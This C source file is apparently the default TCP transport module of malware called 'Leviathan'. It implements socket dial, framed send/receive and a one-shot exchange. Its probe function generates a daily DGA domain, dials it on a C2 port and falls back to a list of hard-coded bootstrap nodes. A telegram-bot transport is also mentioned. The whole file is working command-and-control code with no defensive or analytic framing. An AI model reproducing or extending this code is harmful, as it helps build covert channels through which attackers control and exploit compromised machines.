/*
 * LEVIATHAN — DEFAULT TCP TRANSPORT HELPER
 *
 * Implements the ctx-less Transport vtable declared in transport.h:
 *
 *   int  lv_transport_default_init    (void);
 *   int  lv_transport_default_probe   (void);
 *   void lv_transport_default_shutdown(void);
 *   int  lv_transport_default_exchange(const NetEndpoint *ep,
 *                                     const NetMsg *out,
 *                                     u8 *reply, u32 reply_cap);
 *   int  lv_transport_default_send    (SOCKET s, const u8 *data, u32 len);
 *   int  lv_transport_default_recv    (SOCKET s, u8 *out, u32 cap);
 *   SOCKET lv_transport_default_dial  (const NetEndpoint *ep);
 *
 * The pool (pool.c) keeps one warm socket per Protocol via
 * net_dial_tcp / net_send_framed / net_recv_framed, so this helper
 * only needs to coordinate with those primitives. There is no
 * per-transport local state — everything is socket-on-pool, and the
 * pool owns the socket. Per-protocol transports that want bespoke
 * behaviour override the op they care about and keep delegating the
 * rest to these helpers.
 *
 * lv_transport_default_probe() is the trickiest: without a live socket
 * in hand, we open + immediately close a TCP connect against the DGA
 * endpoint + bootstrap list. Returns 1 if any of them reaches the SYN-
 * ACKed state, 0 otherwise. The router uses this as a "do I bother
 * routing here?" hint before spending a frame on a transport that's
 * unlikely to deliver.
 */

#include "../../include/leviathan.h"
#include "../../include/network.h"
#include "../transport.h"

extern const char *const lv_bootstrap_nodes[];

/* ═══════ GLOBAL (process-wide) STATE ═══════
 * A single static SOCKET used only by `exchange()` (which the router
 * only invokes once per send and not in parallel). The stream-mode
 * `send`/`recv` ops are socket-on-pool and don't touch this. */
static SOCKET g_default_sock = INVALID_SOCKET;
static int    g_default_initialised = 0;

/* ═══════ INIT / SHUTDOWN ═══════ */
int lv_transport_default_init(void)
{
    /* No allocations, no global setup beyond what WSADATA already does
     * (lv_net_init) owns that). Mark initialised so probe() can run. */
    g_default_initialised = 1;
    g_default_sock        = INVALID_SOCKET;
    return 1;
}

void lv_transport_default_shutdown(void)
{
    if (g_default_sock != INVALID_SOCKET) {
        closesocket(g_default_sock);
        g_default_sock = INVALID_SOCKET;
    }
    g_default_initialised = 0;
}

/* ═══════ PROBE — try to reach ANY DGA/bootstrap node ═══════ */
int lv_transport_default_probe(void)
{
    extern void lv_dga_generate(char *domain, u32 max_len);
    char domain[64];
    NetEndpoint ep;
    SOCKET s;
    int   i;
    int   ok = 0;

    if (!g_default_initialised) return 0;

    /* First candidate: today's DGA domain. */
    lv_dga_generate(domain, sizeof(domain) - 1);
    domain[sizeof(domain) - 1] = 0;
    ep.host       = domain;
    ep.port       = (u16)LV_C2_PORT;
    ep.timeout_ms = 1500;
    s = net_dial_tcp(&ep);
    if (s != INVALID_SOCKET) { closesocket(s); return 1; }

    /* Bootstrap fallback list. */
    for (i = 0; lv_bootstrap_nodes[i]; i++) {
        ep.host       = lv_bootstrap_nodes[i];
        ep.port       = (u16)LV_C2_PORT;
        ep.timeout_ms = 1500;
        s = net_dial_tcp(&ep);
        if (s != INVALID_SOCKET) { closesocket(s); ok = 1; break; }
    }
    return ok;
}

/* ═══════ DIAL — TCP dial to the given endpoint ═══════ */
SOCKET lv_transport_default_dial(const NetEndpoint *ep)
{
    if (!ep) return INVALID_SOCKET;
    return net_dial_tcp(ep);
}

/* ═══════ SEND / RECV — stream mode, socket-on-pool ═══════ */
int lv_transport_default_send(SOCKET s, const u8 *data, u32 len)
{
    return net_send_framed(s, data, len);
}

int lv_transport_default_recv(SOCKET s, u8 *out, u32 cap)
{
    u32 got = 0;
    int rc = net_recv_framed(s, out, cap, &got);
    if (rc <= 0) return rc;
    return (int)got;
}

/* ═══════ EXCHANGE — half-duplex one-shot RPC ═══════
 *
 * Used by routers that prefer a single call covering dial + send +
 * recv + close. The router pulls the framed bytes off the pool's
 * socket itself most of the time, so `exchange()` is mostly for the
 * transports that need a one-shot path (telegram-bot, etc.). We keep
 * a default impl that just does dial+send+recv+close synchronously. */
int lv_transport_default_exchange(const NetEndpoint *ep,
                                   const NetMsg *out,
                                   u8 *reply, u32 reply_cap)
{
    SOCKET s;
    u32   env_len, got = 0;
    int   rc;

    if (!ep || !out) return 0;
    if (out->payload_len > sizeof(out->payload)) return 0;

    /* Close any leftover static socket (exchange is single-flight). */
    if (g_default_sock != INVALID_SOCKET) {
        closesocket(g_default_sock);
        g_default_sock = INVALID_SOCKET;
    }

    s = lv_transport_default_dial(ep);
    if (s == INVALID_SOCKET) return 0;
    g_default_sock = s;

    env_len = (u32)sizeof(NetMsg) - (u32)sizeof(out->payload) + out->payload_len;
    rc = net_send_framed(s, (const u8 *)out, env_len);
    if (rc <= 0) { closesocket(s); g_default_sock = INVALID_SOCKET; return 0; }

    /* Optional reply — caller passes reply_cap > 0 if it wants one. */
    if (reply && reply_cap > 0) {
        rc = net_recv_framed(s, reply, reply_cap, &got);
        if (rc <= 0) got = 0;
    }

    closesocket(s);
    g_default_sock = INVALID_SOCKET;
    return (int)got;
}
